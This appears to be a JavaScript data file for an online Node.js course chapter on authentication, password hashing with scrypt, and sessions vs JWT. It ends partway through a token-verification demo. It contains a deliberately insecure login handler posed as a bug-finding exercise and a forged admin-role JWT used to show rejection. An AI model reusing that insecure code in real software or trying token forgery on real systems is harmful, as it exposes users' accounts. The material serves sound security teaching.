// Chapter 10 — Authentication & Authorization
COURSE.register({
  id: "ch10",
  title: "Authentication & Authorization",
  priority: "Must know",
  ticket: `<p><b>From:</b> Priya · <b>To:</b> you · <b>Ticket:</b> TF-110</p>
    <p>TaskFlow is going to its first paying customer next week, and right now <b>anyone</b> can read and delete <b>everyone's</b> tasks. Please: (1) add accounts: register and login, with passwords stored properly (I've seen a codebase with <code>md5(password)</code>, don't make me cry); (2) protect every <code>/v1/tasks</code> route; (3) a user must only see and change <i>their own</i> tasks, admins see all; (4) the React team asks "JWT in localStorage or a cookie?": give me an answer with reasons; (5) Security wants to know what we'd do about refresh tokens and "Login with Google" later. Keep secrets out of the repo.</p>`,
  intro: `<p>Auth questions are in almost every Node interview, and they're where confident wrong answers are most common ("JWT is encrypted", "CORS protects my API", "hash with SHA-256"). This chapter adds real accounts to TaskFlow: hashed passwords with <code>scrypt</code>, a signed access token, a <code>requireAuth</code> middleware, and per-user ownership checks in the service layer. You'll also learn sessions vs JWT, cookie flags, CSRF, RBAC, refresh-token rotation and what OAuth 2.0 / OpenID Connect actually do. All secrets in this chapter are <b>dummy values</b>; every Node example ran on Node 22.23.4 with real output.</p>`,
  lessons: [
    // ───────────────────────── Lesson 1
    {
      id: "authn-vs-authz",
      title: "Authentication vs authorization: 401, 403 and 404",
      priority: "Must know",
      crash: true,
      minutes: 12,
      blocks: [
        { type: "predict", question: "Bob is logged in. He requests Alice's task. Which response is the safest default for TaskFlow?",
          code: `GET /v1/tasks/1
Authorization: Bearer <Bob's valid token>
// task 1 exists and belongs to Alice`,
          options: ["200 with the task: Bob is logged in", "401 Unauthorized", "403 Forbidden", "404 Not Found"], answer: 3,
          explain: `Bob <b>is</b> authenticated, so 401 is wrong. 403 is technically honest ("exists, but not for you"), but it confirms that task 1 exists, which leaks information about other users' data. For resources that belong to one user, many APIs answer <b>404</b>: "for you, this doesn't exist". 403 is right when the resource is not secret but the action is forbidden (e.g. a member calling an admin-only endpoint). Never 200: that's the #1 API security bug (BOLA, see lesson 5).` },
        { type: "callout", kind: "why", title: "Why this matters", html: `<p>Interviewers start auth questions with "What's the difference between authentication and authorization?" A memorised one-liner isn't enough; they follow up with "which status code?", "where in Express does each check live?" and "how would a user read someone else's data?". The bugs in real APIs are almost always in authorization, not login.</p>` },
        { type: "text", html: `<p><b>Authentication (authn)</b> answers <i>who are you?</i> The client proves an identity: a password, a session cookie, a token, a passkey. Result: <code>req.user = { id: 42, role: "member" }</code>.</p>
          <p><b>Authorization (authz)</b> answers <i>are you allowed to do this, to this thing?</i> It needs both the user <b>and</b> the resource: "may user 42 delete task 7?". It runs on every request, after authentication.</p>
          <p>Status codes (RFC 9110):</p>
          <ul><li><b>401 Unauthorized</b>: really means "unauthenticated". No credentials, or bad/expired ones. Send a <code>WWW-Authenticate</code> header saying which scheme (e.g. <code>Bearer</code>). The client should log in again.</li>
          <li><b>403 Forbidden</b>: "I know who you are, and the answer is no." Logging in again won't help.</li>
          <li><b>404 Not Found</b>: also used on purpose to hide resources the user may not know exist.</li></ul>
          <p>Where each check lives in TaskFlow: authentication is <b>middleware</b> (<code>requireAuth</code>, runs before the router, same for every route). Authorization is in the <b>service</b>, because it depends on data (who owns this task?) and must also hold when the service is called from a queue worker or a test.</p>` },
        { type: "callout", kind: "analogy", title: "Frontend analogy", html: `<p>In Angular, a route guard like <code>canActivate: [authGuard]</code> is authentication-ish ("logged in?"), and hiding the Delete button when <code>task.ownerId !== me.id</code> is authorization-ish. <b>Where it breaks:</b> frontend checks are only UX. Anyone can call your API with <code>curl</code>. Every rule the UI enforces must be enforced again on the server.</p>` },
        { type: "stepper", title: "One TaskFlow request through authn and authz", note: "Bob asks for Alice's task. Watch which layer stops him.",
          steps: [
            { label: "Request arrives", html: "Bob's React app calls <code>GET /v1/tasks/1</code> with <code>Authorization: Bearer eyJ…</code>.", lanes: { middleware: ["requestId", "logger", "json"], auth: [], service: [], result: [] } },
            { label: "requireAuth (authn)", html: "Verifies the token signature and expiry. Valid → <code>req.user = { id: 2, role: 'member' }</code>. Invalid or missing → <b>401</b> + <code>WWW-Authenticate: Bearer</code>, and the router never runs.", lanes: { middleware: ["✓"], auth: ["token valid", "req.user = Bob"], service: [], result: [] } },
            { label: "Controller", html: "Parses <code>:id</code> and calls <code>service.get(req.user, 1)</code>. The user is passed in explicitly; the service never reads <code>req</code>.", lanes: { middleware: ["✓"], auth: ["✓"], service: ["get(Bob, 1)"], result: [] } },
            { label: "Service (authz)", html: "Loads task 1: <code>ownerId: 1</code> (Alice). Bob is not admin and not the owner → throw <code>NotFoundError</code>.", lanes: { middleware: ["✓"], auth: ["✓"], service: ["owner = Alice", "canSee? no"], result: [] } },
            { label: "errorHandler", html: "Answers <b>404</b> Problem Details: <code>Task 1 not found</code>. Same as a task that truly doesn't exist.", lanes: { middleware: ["✓"], auth: ["✓"], service: ["NotFoundError"], result: ["404"] } },
          ] },
        { type: "code", lang: "node", label: "project/api/src/auth/auth.js: requireAuth (excerpt) and app wiring", code: `// Middleware: verifies "Authorization: Bearer <jwt>" and sets req.user = { id, role }.
export function requireAuth(config) {
  return (req, res, next) => {
    const [scheme, token] = (req.get("authorization") ?? "").split(" ");
    const claims = scheme === "Bearer" ? verifyToken(token, { secret: config.jwtSecret }) : null;
    if (!claims) {
      res.set("WWW-Authenticate", "Bearer");
      throw new UnauthorizedError(); // Express 5 forwards sync throws to errorHandler
    }
    req.user = { id: Number(claims.sub), role: claims.role };
    next();
  };
}

// src/app.js
app.use("/v1/auth", createAuthRouter({ users: userRepo, config }));      // public: register/login
app.use("/v1/tasks", requireAuth(config), createTasksRouter(tasks));     // protected`,
          output: `GET /v1/tasks → 401 {"type":"about:blank","title":"Unauthorized","status":401,"detail":"Authentication required","requestId":"…"}
GET /v1/tasks [tampered] → 401 {"type":"about:blank","title":"Unauthorized","status":401,"detail":"Authentication required","requestId":"…"}
GET /v1/tasks/1 [bob] → 404 {"type":"about:blank","title":"Not Found","status":404,"detail":"Task 1 not found","requestId":"…"}`,
          note: "Lines from <code>node smoke.mjs</code> in <code>project/api</code> (full run in lesson 5). The service's ownership check is shown in lesson 5." },
        { type: "text", html: `<p><b>Real-world use:</b> put authentication in one place (an app-level or router-level middleware) so no route can forget it. Then make authorization impossible to skip: the service takes <code>user</code> as a required first argument, so every call site must decide whose request this is.</p>` },
        { type: "list", style: "mistakes", title: "Common mistakes", items: [
          "Returning 403 for \"not logged in\" (should be 401) or 401 for \"logged in but not allowed\" (should be 403/404).",
          "Checking only <i>that</i> a user is logged in, never <i>which</i> user owns the resource.",
          "Relying on the frontend hiding buttons as the authorization layer.",
          "Adding <code>requireAuth</code> route by route and forgetting one, instead of mounting it on the whole router.",
          "Reading <code>req.user</code> deep inside the data layer, so the same code can't run from a job or test.",
        ] },
        { type: "interviewer", level: "Beginner", priority: "Must know", q: "What's the difference between authentication and authorization, and which status codes go with them?",
          short: `<p>Authentication proves who the caller is: password, session cookie or token, ending with a known user. Authorization decides whether that user may do this action on this resource, and it runs on every request. A missing or invalid credential is a 401 with a <code>WWW-Authenticate</code> header. A known user who isn't allowed gets 403, or 404 when I don't want to confirm the resource exists, like another user's task. In Express I put authentication in middleware and authorization in the service, because it needs the data.</p>`,
          wrong: `<p>"Authentication is login, authorization is the token." (Both login and token checks are authentication; authorization is the per-resource permission check.)</p>`,
          followup: "Why might you return 404 instead of 403?" },
        { type: "exercise", kind: "guided", title: "Pick the status code", html: `<p>For each request, give the status: (a) no <code>Authorization</code> header; (b) token expired 2 minutes ago; (c) member calls <code>DELETE /v1/admin/users/5</code>; (d) member requests another member's task; (e) member requests task 999 that doesn't exist.</p>`,
          solution: `<p>(a) 401 + <code>WWW-Authenticate: Bearer</code>. (b) 401: credentials are no longer valid, the client should refresh or log in. (c) 403: the endpoint isn't secret; the role isn't allowed. (d) 404 in TaskFlow (hide existence; 403 is also defensible if you document it). (e) 404. Note (d) and (e) look identical to the client, which is the point.</p>` },
        { type: "exercise", kind: "independent", title: "Where does each check go?", html: `<p>Place each check in middleware, controller or service and say why: (1) token signature valid; (2) "only the owner may rename a task"; (3) "admins only" for <code>/v1/admin/*</code>; (4) "done tasks can't be deleted by members".</p>`,
          solution: `<p>(1) Middleware: same for every route, no data needed. (2) Service: needs the loaded task's <code>ownerId</code>. (3) Router-level middleware (<code>requireRole("admin")</code>) is fine: it only needs <code>req.user.role</code>, not data. (4) Service: business rule that depends on task state; it must also apply from jobs and tests.</p>` },
        { type: "quiz", questions: [
          { q: "A request has a correctly signed token that expired yesterday. Status?", options: ["200", "401", "403", "500"], answer: 1, explain: "Expired credentials are not valid credentials: 401, so the client knows to refresh or log in again." },
          { q: "Which header should a 401 response include?", options: ["Location", "WWW-Authenticate", "Retry-After", "Set-Cookie"], answer: 1, explain: "RFC 9110 requires a <code>WWW-Authenticate</code> challenge with 401, e.g. <code>WWW-Authenticate: Bearer</code>." },
          { q: "Why does TaskFlow's ownership check live in the service, not in middleware?", options: ["Middleware can't throw", "It needs the loaded task (its owner) and must also apply outside HTTP", "Services run faster", "Express 5 requires it"], answer: 1, explain: "Authorization depends on data (<code>task.ownerId</code>) and on the business rule, so it belongs where the data and rules are, and it then protects every caller." },
          { q: "The React app hides the Delete button for other users' tasks. Is the API protected?", options: ["Yes", "No: any client can call the API directly", "Only with CORS", "Only in production"], answer: 1, explain: "UI checks are UX. curl, Postman or a script can call the API; the server must enforce the rule. CORS doesn't help either: it isn't authentication." },
        ] },
        { type: "list", style: "takeaways", title: "Takeaways", items: [
          "Authentication = who you are; authorization = what you may do to this resource.",
          "401 = no/invalid credentials (+ <code>WWW-Authenticate</code>); 403 = known but not allowed; 404 can hide other users' resources.",
          "Authenticate once in middleware mounted on the whole router.",
          "Authorize in the service with the user passed explicitly.",
          "Frontend checks are UX, never security.",
        ] },
        { type: "list", style: "checklist", title: "You can now…", items: [
          "Explain authn vs authz with a TaskFlow example and the right status codes.",
          "Say where <code>requireAuth</code> and the ownership check live, and why.",
          "Decide between 403 and 404 for a forbidden resource and justify it.",
        ] },
        { type: "refs", links: [
          { title: "RFC 9110 HTTP Semantics: 401 Unauthorized", url: "https://www.rfc-editor.org/rfc/rfc9110#name-401-unauthorized" },
          { title: "MDN: WWW-Authenticate", url: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/WWW-Authenticate" },
          { title: "OWASP Authorization Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html" },
        ] },
      ],
    },

    // ───────────────────────── Lesson 2
    {
      id: "password-hashing",
      title: "Storing passwords: hashing with scrypt, bcrypt and Argon2",
      priority: "Must know",
      crash: true,
      minutes: 15,
      blocks: [
        { type: "predict", question: "TaskFlow's old prototype stored <code>sha256(password)</code>. The database leaks. What's the main problem?",
          code: `users
id | email             | password_hash
1  | alice@example.com | 5e884898da28047151d0e56f8dc62927...
2  | bob@example.com   | 5e884898da28047151d0e56f8dc62927...`,
          options: ["Nothing: SHA-256 can't be reversed", "SHA-256 is fast and unsalted: attackers try billions of guesses per second and can see Alice and Bob share a password", "SHA-256 output is too short", "The hash should be encrypted with AES instead"], answer: 1,
          explain: `Hashes aren't "reversed", they're <b>guessed</b>: hash every common password and compare. A general-purpose hash like SHA-256 is designed to be fast, so GPUs try enormous numbers per second. No salt means identical passwords give identical hashes (Alice and Bob above), and precomputed tables work. Encryption is worse: whoever gets the key gets every password. Use a <b>slow, salted password hash</b>: Argon2id, scrypt or bcrypt.` },
        { type: "callout", kind: "why", title: "Why this matters", html: `<p>"How do you store passwords?" is a classic screen question. The answer that passes: <i>never plain text, never encrypted, never a fast hash; use a slow, salted, memory-hard password hashing function with tuned cost, and compare in constant time</i>. Bonus points: knowing bcrypt's 72-byte limit and how to raise the cost later.</p>` },
        { type: "text", html: `<p>Terms:</p>
          <ul><li><b>Hash</b>: a one-way function: easy to compute from the password, infeasible to compute backwards.</li>
          <li><b>Salt</b>: random bytes, unique per password, stored next to the hash. Same password → different hashes, and precomputed tables become useless.</li>
          <li><b>Work factor / cost</b>: how slow (and for Argon2/scrypt, how much memory) one hash takes. Slow for you once per login, slow for the attacker for every guess.</li>
          <li><b>Memory-hard</b>: needs lots of RAM per guess, which makes GPU/ASIC attacks expensive. Argon2id and scrypt are; bcrypt is not, but is still acceptable.</li></ul>
          <p>OWASP's Password Storage Cheat Sheet lists, in order: <b>Argon2id</b> (minimum 19 MiB memory, 2 iterations, 1 parallelism), <b>scrypt</b> (minimum N=2<sup>17</sup>, r=8, p=1), <b>bcrypt</b> (cost ≥ 10; input limited to <b>72 bytes</b>), and PBKDF2 (600,000 iterations with HMAC-SHA-256) only where FIPS-140 compliance demands it.</p>
          <p>Node has <code>crypto.scrypt</code> built in, so TaskFlow uses it with zero dependencies (Argon2id needs the <code>argon2</code> npm package; <code>bcrypt</code>/<code>bcryptjs</code> are also common). Use the <b>async</b> version: it runs on libuv's thread pool, so the main thread keeps serving requests while a hash is computed. The sync version would block the event loop for the whole hash (Chapter 2).</p>` },
        { type: "callout", kind: "analogy", title: "Frontend analogy", html: `<p>A salt is like the <code>key</code> prop that makes two identical list items distinct: same content, different identity. <b>Where it breaks:</b> a <code>key</code> is for React's diffing; a salt is a security mechanism and must be random and unique per password, never derived from the email or a constant.</p>` },
        { type: "diagram", html: `<div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(min(100%,240px),1fr));gap:12px;font-size:.9em">
<div><b>Register</b><pre style="white-space:pre-wrap">password + random salt
   → scrypt(N=2^17, r=8, p=1)
   → store "scrypt$N$r$p$salt$key"</pre></div>
<div><b>Login</b><pre style="white-space:pre-wrap">load stored string
   → same params + same salt
   → scrypt(password) → key'
   → timingSafeEqual(key, key')</pre></div></div>`,
          caption: "Register stores the algorithm, cost parameters, salt and derived key in one string. Login recomputes with the stored salt and parameters and compares in constant time. Because the parameters travel with the hash, you can raise the cost later and rehash each user at their next successful login." },
        { type: "code", lang: "node", label: "project/api/src/auth/password.js (excerpt)", code: `import { scrypt, randomBytes, timingSafeEqual } from "node:crypto";
import { promisify } from "node:util";

const scryptAsync = promisify(scrypt); // async: runs on the libuv thread pool, not the main thread
const N = 2 ** 17, r = 8, p = 1, KEYLEN = 32;
const MAXMEM = 256 * 1024 * 1024; // N=2^17,r=8 needs 128 MiB; Node's default maxmem is 32 MiB

export async function hashPassword(password) {
  const salt = randomBytes(16); // unique per user → same password, different hash
  const key = await scryptAsync(password.normalize("NFC"), salt, KEYLEN, { N, r, p, maxmem: MAXMEM });
  return \`scrypt$\${N}$\${r}$\${p}$\${salt.toString("base64url")}$\${key.toString("base64url")}\`;
}

export async function verifyPassword(password, stored) {
  const [alg, n, rr, pp, salt, key] = stored.split("$");
  if (alg !== "scrypt") return false;
  const expected = Buffer.from(key, "base64url");
  const actual = await scryptAsync(password.normalize("NFC"), Buffer.from(salt, "base64url"), expected.length,
    { N: Number(n), r: Number(rr), p: Number(pp), maxmem: MAXMEM });
  return timingSafeEqual(actual, expected); // constant-time compare
}`,
          note: "See <code>hash.mjs</code> below for it running." },
        { type: "code", lang: "node", label: "hash.mjs (run from project/api)", code: `import { hashPassword, verifyPassword } from "./src/auth/password.js";

const a = await hashPassword("correct horse battery");
const b = await hashPassword("correct horse battery");
console.log(a.split("$").slice(0, 4).join("$"), "…");     // algorithm and cost are stored in the hash
console.log("same password, same hash?", a === b);         // false: random salt per hash
console.log("right password:", await verifyPassword("correct horse battery", a));
console.log("wrong password:", await verifyPassword("correct horse batterY", a));

const t = performance.now();
await hashPassword("x".repeat(12));
console.log("one hash slower than 100 ms?", performance.now() - t > 100); // slow on purpose`,
          output: `scrypt$131072$8$1 …
same password, same hash? false
right password: true
wrong password: false
one hash slower than 100 ms? true`,
          note: "Walkthrough: two hashes of the same password differ (salt). <code>verifyPassword</code> reads N, r, p and the salt back from the string. Why <code>maxmem</code>? scrypt needs about 128 × N × r bytes = 128 MiB here, and Node refuses anything above its 32 MiB default. On the course laptop one hash took over a second; measure on your servers and tune." },
        { type: "text", html: `<p><b>Real-world use in TaskFlow's login</b> (<code>src/auth/auth.js</code>): look the user up by email, then verify. If the email doesn't exist, we still run <code>verifyPassword</code> against a dummy hash so both failures take about the same time (otherwise response time reveals which emails are registered), and we return the same message: <i>Invalid email or password</i>. The password rule is 12–128 characters, no forced symbols (OWASP/NIST favour length and breached-password checks over composition rules). The upper limit stops someone posting a 10 MB "password" to burn CPU.</p>` },
        { type: "list", style: "mistakes", title: "Common mistakes", items: [
          "Fast hashes (MD5, SHA-1, SHA-256) or encryption for passwords.",
          "One global salt, or a salt derived from the email.",
          "<code>crypto.scryptSync</code> / <code>bcrypt.hashSync</code> in a request handler: blocks the event loop for the whole hash.",
          "Comparing hashes with <code>===</code> (timing leak) instead of <code>crypto.timingSafeEqual</code> or the library's compare function.",
          "Different error messages for \"no such user\" and \"wrong password\" (user enumeration).",
          "bcrypt with passwords over 72 bytes silently truncated: two long passwords with the same 72-byte prefix both match.",
        ] },
        { type: "interviewer", level: "Intermediate", priority: "Must know", q: "How do you store user passwords in a Node API?",
          short: `<p>I never store them; I store a slow, salted password hash. Argon2id is OWASP's first choice, scrypt and bcrypt are fine. TaskFlow uses Node's built-in <code>crypto.scrypt</code> with N=2<sup>17</sup>, r=8, p=1 and a random 16-byte salt, and stores algorithm, parameters, salt and key in one string so I can raise the cost later and rehash on login. I use the async API so hashing runs on the thread pool, compare with <code>timingSafeEqual</code>, and give one error message for unknown email and wrong password.</p>`,
          detail: `<p>Also: rate-limit and lock out per account and per IP (Chapter 11), check new passwords against a breached-password list, and consider a <b>pepper</b> (an extra secret kept outside the DB, e.g. in a KMS) for defence in depth.</p>`,
          wrong: `<p>"I hash with SHA-256 plus a salt." (Salted, but still a fast hash: GPU-friendly guessing.) Or: "I encrypt passwords with AES." (Reversible by anyone with the key.)</p>`,
          followup: "How would you migrate 1 million users from bcrypt cost 10 to Argon2id without forcing resets?" },
        { type: "bughunt", html: `<p>A teammate's login handler. It works in tests. Find at least three problems.</p>`,
          code: `app.post("/login", async (req, res) => {
  const user = await users.findByEmail(req.body.email);
  if (!user) return res.status(404).json({ error: "No account with that email" });
  const hash = crypto.createHash("sha256").update(req.body.password).digest("hex");
  if (hash !== user.passwordHash) return res.status(401).json({ error: "Wrong password" });
  res.json({ token: makeToken(user) });
});`,
          hint: "Think about the hash function, the error messages, the comparison and the input types.",
          answer: `<p>(1) SHA-256 is a fast, unsalted hash: use scrypt/Argon2id/bcrypt with a per-user salt. (2) 404 "No account" vs 401 "Wrong password" lets attackers enumerate registered emails; return one 401 message and do a dummy hash when the user doesn't exist so timing matches. (3) <code>!==</code> on hashes is not constant-time; use <code>timingSafeEqual</code> or the library's verify. (4) No type validation: <code>req.body.email</code> could be an object (Chapter 9 injection) and a huge password burns CPU; validate strings and lengths first. (5) No rate limiting on login (Chapter 11).</p>` },
        { type: "exercise", kind: "guided", title: "Rehash on login", html: `<p>Priya raises N from 2<sup>16</sup> to 2<sup>17</sup>. Existing hashes keep the old N in their string. Write <code>needsRehash(stored)</code> and say where in the login flow you'd call it.</p>`,
          solution: `<pre>const needsRehash = (stored) =&gt; {
  const [alg, n] = stored.split("$");
  return alg !== "scrypt" || Number(n) &lt; 2 ** 17;
};
// login: after verifyPassword(...) === true
if (needsRehash(user.passwordHash)) await users.setHash(user.id, await hashPassword(password));</pre>
<p>Only after a <b>successful</b> verify, because that's the only moment you have the plain password. Users who never log in keep the old hash (you can force a reset for them later).</p>` },
        { type: "exercise", kind: "independent", title: "Migrate bcrypt users", html: `<p>NoteHub (Chapter 9) has 50,000 users with bcrypt hashes (<code>$2b$10$…</code>). TaskFlow uses scrypt. Plan a migration with no forced resets.</p>`,
          solution: `<p>Keep both verifiers: detect the format by prefix (<code>$2b$</code> → bcrypt verify, <code>scrypt$</code> → ours). On successful bcrypt login, rehash with scrypt and save. After a deadline (e.g. 6 months), mark remaining bcrypt users as "reset required". Don't wrap bcrypt in scrypt unless you must upgrade everyone at once (that's a valid option too: <code>scrypt(bcryptHash)</code>, verified in two steps).</p>` },
        { type: "quiz", questions: [
          { q: "What does a salt protect against?", options: ["Slow logins", "Precomputed tables and spotting users who share a password", "SQL injection", "Token theft"], answer: 1, explain: "A unique random salt per password makes identical passwords hash differently and makes precomputed (rainbow) tables useless. It doesn't slow guessing of one hash; the work factor does that." },
          { q: "Why use <code>crypto.scrypt</code> (async) instead of <code>scryptSync</code> in a handler?", options: ["It's more secure", "The async version runs on the libuv thread pool, so the event loop stays free", "Sync is deprecated", "Async uses less memory"], answer: 1, explain: "Same algorithm and result. The sync version blocks the single main thread for the whole hash, freezing every other request." },
          { q: "What's bcrypt's well-known input limit?", options: ["16 bytes", "32 bytes", "72 bytes", "No limit"], answer: 2, explain: "bcrypt only uses the first 72 bytes of input. Longer inputs are truncated (or rejected, depending on the library), so set a sane max length or prefer Argon2id/scrypt." },
          { q: "Why store <code>scrypt$131072$8$1$salt$key</code> instead of just the key?", options: ["It's shorter", "Verification needs the salt and parameters, and you can upgrade cost later", "Base64 requires it", "To encrypt it"], answer: 1, explain: "Verify must reuse the same salt and parameters. Storing them per hash lets old and new costs coexist during a gradual upgrade." },
        ] },
        { type: "list", style: "takeaways", title: "Takeaways", items: [
          "Passwords: slow, salted, memory-hard hash. Argon2id > scrypt > bcrypt (all acceptable); never fast hashes or encryption.",
          "Store algorithm + parameters + salt with the hash so you can rehash on login.",
          "Use async hashing: it runs on the thread pool, not the event loop.",
          "Constant-time compare; one error message and similar timing for unknown email vs wrong password.",
          "Validate type and length before hashing.",
        ] },
        { type: "list", style: "checklist", title: "You can now…", items: [
          "Explain salt, work factor and memory-hardness in plain words.",
          "Hash and verify a password with <code>crypto.scrypt</code> and <code>timingSafeEqual</code>.",
          "Spot fast-hash, enumeration and timing bugs in a login handler.",
          "Plan a cost upgrade or algorithm migration without forced resets.",
        ] },
        { type: "refs", links: [
          { title: "OWASP Password Storage Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html" },
          { title: "Node.js crypto.scrypt", url: "https://nodejs.org/api/crypto.html#cryptoscryptpassword-salt-keylen-options-callback" },
          { title: "Node.js crypto.timingSafeEqual", url: "https://nodejs.org/api/crypto.html#cryptotimingsafeequala-b" },
          { title: "OWASP Authentication Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html" },
        ] },
      ],
    },

    // ───────────────────────── Lesson 3
    {
      id: "sessions-vs-jwt",
      title: "Sessions vs JWT: what a token really is",
      priority: "Must know",
      crash: true,
      minutes: 18,
      blocks: [
        { type: "predict", question: "A TaskFlow access token is a JWT. A user pastes it into a decoder website. What can they see?",
          code: `eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9
.eyJzdWIiOiI0MiIsInJvbGUiOiJtZW1iZXIiLCJpYXQiOjE3NjcyMjU2MDAsImV4cCI6MTc2NzIyNjUwMH0
.b-ugQJSsYttvAD4HVcDFUQixhZfF6SyQtEL8E1bU2_E`,
          options: ["Nothing: JWTs are encrypted", "Only the header", "The header and the payload (user id, role, expiry): base64url isn't encryption", "Everything including the server's secret"], answer: 2,
          explain: `A JWT (JSON Web Token) is three base64url parts: <b>header.payload.signature</b>. Base64url is an encoding, not encryption: anyone can decode the first two parts. The signature proves the server created this exact header+payload; it doesn't hide them, and it doesn't reveal the key. So: <b>never put secrets or personal data you wouldn't show the user into a JWT</b>. (Encrypted tokens exist, JWE, but that's not what people mean by "a JWT".)` },
        { type: "callout", kind: "why", title: "Why this matters", html: `<p>"Sessions or JWT?" is one of the most asked Node questions, and the most common wrong answers are "JWT is encrypted" and "JWT is always better because it's stateless". A good answer compares where state lives, how you log someone out, and what you lose on each side.</p>` },
        { type: "text", html: `<p>Two ways to remember who logged in:</p>
          <p><b>Server-side session.</b> After login the server creates a random <b>session id</b>, stores <code>{ userId, role }</code> under that id (memory, Redis, DB), and sends the id in a cookie. Each request: look up the id. The id itself means nothing; the <b>state lives on the server</b>. Logout = delete the session; it takes effect instantly.</p>
          <p><b>Signed token (JWT).</b> After login the server puts claims (<code>sub</code> = user id, <code>role</code>, <code>exp</code> = expiry) in a JSON payload and <b>signs</b> it (HMAC with a secret for <b>HS256</b>; a private key for <b>RS256/ES256/EdDSA</b>). Each request: verify the signature and expiry, no lookup. The <b>state lives in the token</b>. Problem: you can't easily take it back. A stolen or outdated token (role removed, user banned) stays valid until <code>exp</code>. That's why access tokens are short-lived (TaskFlow: 15 minutes) and paired with refresh tokens (lesson 6) or a deny-list.</p>
          <p>Verification rules that matter (RFC 8725): <b>pin the algorithm</b> (accept only the one you use; never <code>alg: "none"</code>, and never let a token pick HMAC when you expect RSA), check <code>exp</code>, and check <code>iss</code>/<code>aud</code> when tokens come from an identity provider. Use a strong random secret (≥ 32 bytes) from config, never the repo.</p>
          <p><b>When to choose what:</b> one web app + one API on the same site → sessions in a cookie are simple and revocable. Many services that each need to verify identity without calling an auth DB, or mobile clients → short-lived JWT access tokens. TaskFlow's API uses a Bearer JWT because the React app, a future mobile app and the scripts in Chapter 13 all call it.</p>` },
        { type: "callout", kind: "analogy", title: "Frontend analogy", html: `<p>A session id is like a React <code>key</code> pointing into server-side state you can't see; a JWT is like props passed down: all the data travels with the request. <b>Where it breaks:</b> props are rebuilt each render, but a JWT can't be "re-rendered": once issued, it says what it says until it expires.</p>` },
        { type: "table", head: ["", "Server session (cookie with id)", "JWT access token"], rows: [
          ["Where state lives", "Server store (Redis/DB)", "Inside the token (signed)"],
          ["Per-request cost", "Store lookup", "Signature check (CPU only)"],
          ["Logout / ban", "Delete session: instant", "Wait for <code>exp</code>, or keep a deny-list (= state again)"],
          ["Scales across services", "Shared store needed", "Any service with the key can verify"],
          ["Size", "~40 bytes id", "Hundreds of bytes on every request"],
          ["Main risks", "CSRF (cookie sent automatically), session fixation", "Theft = valid until expiry; alg confusion; data readable"],
        ] },
        { type: "code", run: true, lang: "js", label: "JWT anatomy explorer: decode the dummy token (pure JS)", code: `// JWT anatomy explorer (dummy token, signed with a course-only secret)
const token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiI0MiIsInJvbGUiOiJtZW1iZXIiLCJpYXQiOjE3NjcyMjU2MDAsImV4cCI6MTc2NzIyNjUwMH0.b-ugQJSsYttvAD4HVcDFUQixhZfF6SyQtEL8E1bU2_E";

// base64url → text. No secret needed: that's the point.
const decode = (part) => atob(part.replace(/-/g, "+").replace(/_/g, "/"));

const [header, payload, signature] = token.split(".");
console.log("header   ", decode(header));
console.log("payload  ", decode(payload));
const claims = JSON.parse(decode(payload));
console.log("issued   ", new Date(claims.iat * 1000).toISOString());
console.log("expires  ", new Date(claims.exp * 1000).toISOString());
console.log("lifetime ", (claims.exp - claims.iat) / 60, "minutes");
console.log("signature", signature.slice(0, 10) + "…", "(only the server's key can check it)");`,
          output: `header    {"alg":"HS256","typ":"JWT"}
payload   {"sub":"42","role":"member","iat":1767225600,"exp":1767226500}
issued    2026-01-01T00:00:00.000Z
expires   2026-01-01T00:15:00.000Z
lifetime  15 minutes
signature b-ugQJSsYt… (only the server's key can check it)`,
          note: "Try it: change <code>\"member\"</code> to <code>\"admin\"</code> in your head. You could re-encode the payload, but you can't produce a matching signature without the key. The next example proves it." },
        { type: "code", lang: "node", label: "project/api/src/auth/token.js (excerpt): minimal HS256 sign/verify", code: `import { createHmac, timingSafeEqual } from "node:crypto";

const b64 = (obj) => Buffer.from(JSON.stringify(obj)).toString("base64url");
const sign = (data, secret) => createHmac("sha256", secret).update(data).digest();
const HEADER = b64({ alg: "HS256", typ: "JWT" });

export function signToken(claims, { secret, ttlSec, now = Date.now() }) {
  const iat = Math.floor(now / 1000);
  const body = \`\${HEADER}.\${b64({ ...claims, iat, exp: iat + ttlSec })}\`;
  return \`\${body}.\${sign(body, secret).toString("base64url")}\`;
}

// Returns the payload, or null for anything wrong (bad shape, wrong alg, bad signature, expired).
export function verifyToken(token, { secret, now = Date.now() }) {
  const parts = typeof token === "string" ? token.split(".") : [];
  if (parts.length !== 3) return null;
  const [h, p, s] = parts;
  try {
    if (JSON.parse(Buffer.from(h, "base64url")).alg !== "HS256") return null; // pin the algorithm: never trust "none"
    const given = Buffer.from(s, "base64url");
    const expected = sign(\`\${h}.\${p}\`, secret);
    if (given.length !== expected.length || !timingSafeEqual(given, expected)) return null;
    const payload = JSON.parse(Buffer.from(p, "base64url"));
    if (!Number.isInteger(payload.exp) || payload.exp <= Math.floor(now / 1000)) return null;
    return payload;
  } catch {
    return null;
  }
}`,
          note: "Hand-rolled to show the anatomy in ~25 lines. In a team codebase you'd normally use a vetted library such as <code>jose</code> (key rotation with <code>kid</code>, asymmetric algorithms, JWKS)." },
        { type: "code", lang: "node", label: "jwt.mjs: valid, forged, alg none, expired, wrong key (run from project/api)", code: `import { signToken, verifyToken } from "./src/auth/token.js";

const secret = "dummy-course-secret-0123456789abcdef"; // demo value only
const token = signToken({ sub: "42", role: "member" }, { secret, ttlSec: 900, now: Date.UTC(2026, 0, 1) });
const [h, p, s] = token.split(".");
console.log("header :", Buffer.from(h, "base64url").toString());
console.log("payload:", Buffer.from(p, "base64url").toString()); // anyone can read this: signed, not encrypted
console.log("sig    :", s.length, "base64url chars");

const at = { secret, now: Date.UTC(2026, 0, 1, 0, 5) };   // 5 minutes later
console.log("valid      →", verifyToken(token, at));

const forged = Buffer.from(JSON.stringify({ sub: "42", role: "admin", iat: 1767225600, exp: 1767226500 })).toString("base64url");
console.log("role=admin →", verifyToken(\`\${h}.\${forged}.\${s}\`, at));          // payload changed, signature doesn't match

